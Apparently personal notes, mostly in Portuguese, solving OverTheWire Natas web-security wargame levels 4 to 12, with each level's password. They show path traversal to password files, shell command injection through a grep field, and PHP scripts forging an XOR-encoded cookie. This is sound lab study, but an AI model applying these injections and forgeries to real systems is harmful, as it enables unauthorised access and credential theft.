natas4:tKOcJIbzM4lTs8hbCmzn5Zr4434fGZQm
natas5:Z0NsrtIkJoKALBCLi5eqFfcRN82Au2oD
natas6:fOIvE0MDtPTgRhqmmvvAOt2EfXR6uQgR

curl http://natas6.natas.labs.overthewire.org/secret.inc -u natas6:fOIvE0MDtPTgRhqmmvvAOt2EfXR6uQgR

FOEIUWGHFEEUHOFUOIU

natas7:jmxSiH3SP6Sonf8dv66ng8v1cIEdjXWr


?page=/etc/natas_webpass/natas8

natas8:a6bZCNYwdKqN5cGP11ZdtPg0iImQQhAB

encodedSecret = 3d3d516343746d4d6d6c315669563362 [base64]

funcao do source

function encodeSecret($secret) {
    return bin2hex(strrev(base64_encode($secret)));
}

eh o inverso da funcao acima

<?php
// Enter your code here, enjoy!
echo base64_decode(strrev(hex2bin("3d3d516343746d4d6d6c315669563362")));
?>

oubWYf2kBq

Access granted. The password for natas9 is Sda6t0vkOPkM8YeOZkAGVhFoaplvlJFd

natas 9

observe o código

grep -i password dictionary.txt

precisamos aplicar algo que leia uma string no fomato da questão 7

em etc/natas_webpass/natas10 de forma a cancelar o grep e depois comentar a chamada do dicionario

então usamos ';' e no fim '#' - dividindo assim o comando em 2, fica assim:

; cat etc/natas_webpass/natas10 #

no comando, e com essa entrada de codigo, do grep teriamos:

grep -i ; cat etc/natas_webpass/natas10 # dictionary.txt

faria um comando grep -i ==> vazio
executaria o cat
comentaria o dicionario

natas10:D44EcsFkLxPIkAAKLosx8z3hxX1Z4MCE

mesmo problema que acima, o lance aqui é que o ';' e o '&' estão sendo filtrados
como caracteres não permitidos

o lance ainda é descobrir um comando que respeite o IF e que faça 

 cat etc/natas_webpass/natas11
 
 o comando preg_match('/[;|&]/',$key)
 
 busca uma expressão regular entao temos de usar um artificio de expressao regular
 para que possamos usar qualquer caractere em qualquer quantidade de vezes
 
 logo teremos
 
.*  etc/natas_webpass/natas11 # 

estamos dizendo ao preg para buscar todos os caracteres case sensistive e nao restringimos nenhum grupo
 

natas11:1KFqoJXi6hRaPluAmk8ESDW4fSysRoIg

data=MGw7JCQ5OC04PT8jOSpqdmkgJ25nbCorKCEkIzlscm5oKC4qLSgubjY%3D

<?php
//encode o texto antes de fazer o XOR
$stringoriginal = json_encode(array( "showpassword"=>"no", "bgcolor"=>"#ffffff"));
//base64
$cookieString = base64_decode('MGw7JCQ5OC04PT8jOSpqdmkgJ25nbCorKCEkIzlscm5oKC4qLSgubjY%3D');
//operacao XOR(COOKIE, StringOriginal)
echo $cookieString ^ $stringoriginal;
?>

= KNHLKNHLKNHLKNHLKNHLKNHLKNHLKNHLKNHLKNHLK

<?php
$key = 'KNHL';
$newString = json_encode(array("showpassword"=>"yes", "bgcolor"=>"#ffffff"));
$cookieData = '';
for ($i = 0; $i < strlen($newString); $i++) {
$cookieData .= $key[$i % strlen($key)] ^ $newString[$i];
}
echo base64_encode($cookieData);
?>

Resultado = MGw7JCQ5OC04PT8jOSpqdmk3LT9pYmouLC0nICQ8anZpbS4qLSguKmkz

curl http://natas11.natas.labs.overthewire.org --user natas11:1KFqoJXi6hRaPluAmk8ESDW4fSysRoIg -v --cookie 'data=MGw7JCQ5OC04PT8jOSpqdmk3LT9pYmouLC0nICQ8anZpbS4qLSguKmkz'

The password for natas12 is YWqo0pjpcXzSIl5NMAVxg12QxeC1w9QG <br>


natas12::YWqo0pjpcXzSIl5NMAVxg12QxeC1w9QG 
 




